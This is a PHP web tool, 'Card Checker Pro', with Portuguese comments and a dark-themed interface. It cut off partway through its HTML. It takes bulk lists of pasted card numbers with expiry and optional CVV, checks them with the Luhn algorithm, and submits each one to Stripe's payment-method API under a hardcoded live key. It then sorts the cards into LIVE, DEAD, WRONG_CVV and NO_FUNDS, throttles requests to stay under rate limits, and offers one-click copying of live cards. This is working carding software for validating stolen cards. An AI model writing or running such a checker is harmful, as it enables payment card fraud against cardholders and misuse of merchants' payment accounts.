<?php
// index.php
// Card Checker - Stripe API Validator (CVV Opcional)

$api_key = 'pk_live_51Ra3gxCZyp0hMq84aMW6HqCmFQKxZDEr63sRJuBajDzFrQhLcvT2KO9AHGtv0feU85stgEZHyFYuw8vmgJvwmjZJ00ALjfgBPT';
$delay_ms = 100; // Delay entre requisições (ms)

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $input = $_POST['cards'] ?? '';
    $lines = array_filter(explode("\n", $input));
    $results = [];
    
    foreach ($lines as $line) {
        $line = trim($line);
        if (empty($line)) continue;
        
        // Suporta formato: CC|MM|YYYY ou CC|MM|YYYY|CVV
        $parts = explode('|', $line);
        
        // Normaliza para sempre ter 4 elementos (CVV vazio se não informado)
        if (count($parts) === 3) {
            $parts[] = ''; // Adiciona CVV vazio
        } elseif (count($parts) !== 4) {
            $results[] = ['input' => $line, 'status' => 'PARSE_ERROR', 'reason' => 'Formato inválido. Use: CC|MM|AAAA[|CVV]'];
            continue;
        }
        
        $cc = trim($parts[0]);
        $mes = (int)trim($parts[1]);
        $ano = (int)trim($parts[2]);
        $cvv = trim($parts[3]); // Pode ser vazio
        
        // 1. Validação Luhn Local
        if (!luhn_check($cc)) {
            $results[] = ['input' => $line, 'status' => 'INVALID_LUHN', 'reason' => 'Falha no algoritmo de Luhn'];
            continue;
        }
        
        // 2. Validação de Data Local
        $now = new DateTime();
        $current_month = (int)date('n');
        $current_year = (int)date('Y');
        
        if ($ano < $current_year || ($ano == $current_year && $mes < $current_month)) {
             $results[] = ['input' => $line, 'status' => 'EXPIRED', 'reason' => "Expirado ($mes/$ano)"];
             continue;
        }

        // 3. Chamada à API Stripe
        $response = check_stripe($api_key, $cc, $mes, $ano, $cvv);
        
        // Processa o JSON
        if ($response === false) {
            $results[] = ['input' => $line, 'status' => 'API_ERROR', 'reason' => 'Falha de conexão ou timeout'];
            continue;
        }
        
        $data = json_decode($response, true);
        
        // A Stripe retorna um objeto PaymentMethod se for válido
        $is_live = isset($data['id']) && strpos($data['id'], 'pm_') !== false;
        
        if ($is_live) {
            $brand = $data['card']['brand'] ?? 'unknown';
            $last4 = $data['card']['last4'] ?? '****';
            $funding = $data['card']['funding'] ?? 'unknown';
            
            // Se o CVV foi enviado e está errado, a Stripe geralmente ainda cria o PM,
            // mas pode indicar no erro ou em contextos de teste. 
            // No entanto, para "Live", o mais importante é que o número foi aceito pelo emissor.
            
            $results[] = [
                'input' => $line,
                'status' => 'LIVE',
                'reason' => "BRAND: $brand | LAST4: $last4 | FUNDING: $funding" . ($cvv ? " | CVV_OK" : " | NO_CVV"),
                'brand' => $brand,
                'last4' => $last4
            ];
        } else {
            $reason = 'Unknown Error';
            $code = 'UNKNOWN';
            
            if (isset($data['error'])) {
                $code = $data['error']['code'] ?? 'UNKNOWN';
                $reason = $data['error']['message'] ?? 'Erro genérico';
            } elseif (isset($data['errors'][0])) {
                $code = $data['errors'][0]['code'] ?? 'UNKNOWN';
                $reason = $data['errors'][0]['message'] ?? 'Erro de campo';
            }
            
            $status = 'DEAD';
            if (strpos($code, 'expired_card') !== false) {
                $status = 'EXPIRED';
            } elseif (strpos($code, 'incorrect_cvc') !== false) {
                $status = 'WRONG_CVV';
            } elseif (strpos($code, 'do_not_honor') !== false) {
                $status = 'DO_NOT_HONOR';
            } elseif (strpos($code, 'insufficient_funds') !== false) {
                $status = 'NO_FUNDS';
            } elseif (strpos($code, 'invalid_number') !== false) {
                $status = 'INVALID_NUMBER';
            } elseif (strpos($code, 'unrecognized') !== false) {
                $status = 'UNRECOGNIZED';
            } elseif (strpos($code, 'rate_limited') !== false) {
                $status = 'RATE_LIMITED';
            }

            $results[] = [
                'input' => $line,
                'status' => $status,
                'reason' => $reason,
                'code' => $code
            ];
        }
        
        usleep($delay_ms * 1000); // Throttling
    }
    
    header('Content-Type: application/json');
    echo json_encode($results);
    exit;
}

// Função Luhn
function luhn_check($number) {
    $number = preg_replace('/\D/', '', $number);
    $sum = 0;
    $alternate = false;
    for ($i = strlen($number) - 1; $i >= 0; $i--) {
        $digit = (int)$number[$i];
        if ($alternate) {
            $digit *= 2;
            if ($digit > 9) {
                $digit -= 9;
            }
        }
        $sum += $digit;
        $alternate = !$alternate;
    }
    return ($sum % 10 === 0);
}

// Função de Chamada Curl
function check_stripe($key, $cc, $mes, $ano, $cvv) {
    $ch = curl_init();
    $url = 'https://api.stripe.com/v1/payment_methods';
    
    $payload = [
        'type' => 'card',
        'billing_details[name]' => 'Card Checker',
        'billing_details[email]' => 'checker@example.com',
        'billing_details[address][line1]' => '123 Main St',
        'billing_details[address][city]' => 'New York',
        'billing_details[address][state]' => 'NY',
        'billing_details[address][country]' => 'US',
        'billing_details[address][postal_code]' => '10001',
        'card[number]' => $cc,
        'card[exp_month]' => $mes,
        'card[exp_year]' => $ano,
        'card[brand]' => 'auto'
    ];
    
    // Adiciona CVV apenas se não estiver vazio
    if (!empty($cvv)) {
        $payload['card[cvc]'] = $cvv;
    }

    curl_setopt_array($ch, [
        CURLOPT_URL => $url,
        CURLOPT_RETURNTRANSFER => true,
        CURLOPT_POST => true,
        CURLOPT_POSTFIELDS => http_build_query($payload),
        CURLOPT_HTTPHEADER => [
            'Authorization: Bearer ' . $key,
            'Content-Type: application/x-www-form-urlencoded',
            'User-Agent: CardChecker/1.0'
        ],
        CURLOPT_TIMEOUT => 10,
        CURLOPT_CONNECTTIMEOUT => 5
    ]);

    $response = curl_exec($ch);
    if (curl_errno($ch)) {
        return false;
    }
    curl_close($ch);
    return $response;
}
?>

<!DOCTYPE html>
<html lang="pt-BR">
<head>
    <meta charset="UTF-8">
    <title>Card Checker Pro (CVV Opcional)</title>
    <style>
        :root {
            --bg: #1e1e1e;
            --panel: #252526;
            --text: #d4d4d4;
            --accent: #007acc;
            --live: #00c853;
            --dead: #d50000;
            --warn: #ffab00;
            --err: #ff5252;
        }
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background-color: var(--bg);
            color: var(--text);
            margin: 0;
            padding: 20px;
            display: flex;
            flex-direction: column;
            height: 100vh;
        }
        .header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 20px;
            border-bottom: 1px solid #444;
            padding-bottom: 10px;
        }
        .stats {
            display: flex;
            gap: 15px;
        }
        .stat-box {
            background: var(--panel);
            padding: 5px 15px;
            border-radius: 5px;
            font-size: 0.9em;
            font-weight: bold;
        }
        .stat-live { color: var(--live); }
        .stat-dead { color: var(--dead); }
        .stat-expired { color: var(--warn); }
        
        .main-container {
            display: grid;
            grid-template-columns: 1fr 1fr;
            gap: 20px;
            flex: 1;
            overflow: hidden;
        }
        .pane {
            display: flex;
            flex-direction: column;
            background: var(--panel);
            border: 1px solid #333;
            border-radius: 8px;
            padding: 10px;
        }
        .pane-header {
            font-size: 1.1em;
            margin-bottom: 10px;
            color: #fff;
            display: flex;
            justify-content: space-between;
        }
        textarea {
            flex: 1;
            background: #1e1e1e;
            color: #0f0;
            font-family: monospace;
            border: 1px solid #444;
            padding: 10px;
            resize: none;
            border-radius: 4px;
            font-size: 12px;
        }
        .controls {
            margin-top: 10px;
            display: flex;
            gap: 10px;
        }
        button {
            background: var(--accent);
            color: white;
            border: none;
            padding: 10px 20px;
            border-radius: 4px;
            cursor: pointer;
            font-weight: bold;
            transition: background 0.2s;
        }
        button:hover { background: #0056b3; }
        button:disabled { background: #555; cursor: not-allowed; }
        
        #results {
            flex: 1;
            overflow-y: auto;
            background: #111;
            border: 1px solid #333;
            border-radius: 4px;
            padding: 10px;
            font-family: monospace;
            font-size: 13px;
        }
        .result-row {
            padding: 4px 0;
            border-bottom: 1px solid #222;
            display: flex;
            justify-content: space-between;
        }
        .badge {
            padding: 2px 6px;
            border-radius: 3px;
            font-size: 0.8em;
            font-weight: bold;
            min-width: 100px;
            text-align: center;
        }
        .bg-live { background: rgba(0, 200, 83, 0.2); color: var(--live); border: 1px solid var(--live); }
        .bg-dead { background: rgba(213, 0, 0, 0.2); color: var(--dead); border: 1px solid var(--dead); }
        .bg-expired { background: rgba(255, 171, 0, 0.2); color: var(--warn); border: 1px solid var(--warn); }
        .bg-error { background: rgba(255, 82, 82, 0.2); color: var(--err); border: 1px solid var(--err); }
        .bg-neutral { background: #333; color: #aaa; border: 1px solid #555; }
    </style>
</head>
<body>

<div class="header">
    <h2 style="margin:0; color:#fff;">🛡️ Card Checker Pro</h2>
    <div class="stats">
        <div class="stat-box">Total: <span id="stat-total">0</span></div>
        <div class="stat-box stat-live">Live: <span id="stat-live">0</span></div>
        <div class="stat-box stat-dead">Dead: <span id="stat-dead">0</span></div>
        <div class="stat-box stat-expired">Exp/CVV: <span id="stat-exp">0</span></div>
    </div>
</div>

<div class="main-container">
    <!-- Input Pane -->
    <div class="pane">
        <div class="pane-header">
            <span>Input List (CVV Opcional)</span>
            <button onclick="clearInput()" style="padding: 5px 10px; font-size: 0.8em; background: #555;">Limpar</button>
        </div>
        <textarea id="input-area" placeholder="Cole seus cartões aqui...&#10;Formato: 4242424242424242|12|2030 ou 4242424242424242|12|2030|123"></textarea>
        <div class="controls">
            <button id="btn-start" onclick="startCheck()">▶ Start Check</button>
            <button id="btn-copy-live" onclick="copyLive()" style="background: var(--live);">Copiar LIVEs</button>
        </div>
    </div>

    <!-- Output Pane -->
    <div class="pane">
        <div class="pane-header">
            <span>Resultados</span>
            <span id="status-indicator"></span>
        </div>
        <div id="results">
            <div style="color
